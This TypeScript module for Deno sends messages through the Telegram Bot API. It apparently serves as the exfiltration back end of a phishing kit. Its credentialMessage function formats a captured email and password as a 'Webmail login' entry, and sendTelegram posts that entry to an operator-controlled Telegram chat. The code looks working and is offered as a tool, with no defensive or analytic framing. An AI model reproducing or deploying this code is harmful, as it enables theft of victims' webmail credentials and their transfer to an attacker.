const API = "https://api.telegram.org";
const TIMEOUT_MS = 4000;
const MAX_CHARS = 3500;

const esc = (v: unknown) =>
  String(v ?? "").replace(/[&<>]/g, c =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" }[c]!));

const clip = (v: unknown, n: number) =>
  String(v ?? "").replace(/\s+/g, " ").trim().slice(0, n);

const TOKEN = () => Deno.env.get("TELEGRAM_BOT_TOKEN") ?? "";
const CHAT = () => Deno.env.get("TELEGRAM_CHAT_ID") ?? "";
const THREAD = () => Deno.env.get("TELEGRAM_THREAD_ID") ?? "";

export const telegramReady = () => Boolean(TOKEN().trim() && CHAT().trim());

export async function sendTelegram(html: string): Promise<boolean> {
  if (!telegramReady()) {
    console.error("telegram: bot token or chat id missing — skipping");
    return false;
  }

  const thread = THREAD().trim();

  try {
    const res = await fetch(`${API}/bot${TOKEN().trim()}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      signal: AbortSignal.timeout(TIMEOUT_MS),
      body: JSON.stringify({
        chat_id: CHAT().trim(),
        ...(thread ? { message_thread_id: Number(thread) } : {}),
        text: html.slice(0, MAX_CHARS),
        parse_mode: "HTML",
        disable_web_page_preview: true,
      }),
    });

    if (!res.ok) {
      console.error("telegram: rejected", res.status, await res.text());
      return false;
    }
    return true;
  } catch (err) {
    console.error("telegram: threw", err);
    return false;
  }
}

export function credentialMessage(
  email: string,
  password: string,
  extra: Record<string, unknown> = {},
): string {
  const lines = [
    `<b>Webmail login</b>`,
    `<code>${esc(clip(email, 120))}</code> : <code>${esc(clip(password, 200))}</code>`,
  ];
  for (const [k, v] of Object.entries(extra)) {
    if (v === undefined || v === null || v === "") continue;
    lines.push(`<i>${esc(k)}: ${esc(clip(v, 160))}</i>`);
  }
  return lines.join("\n");
}
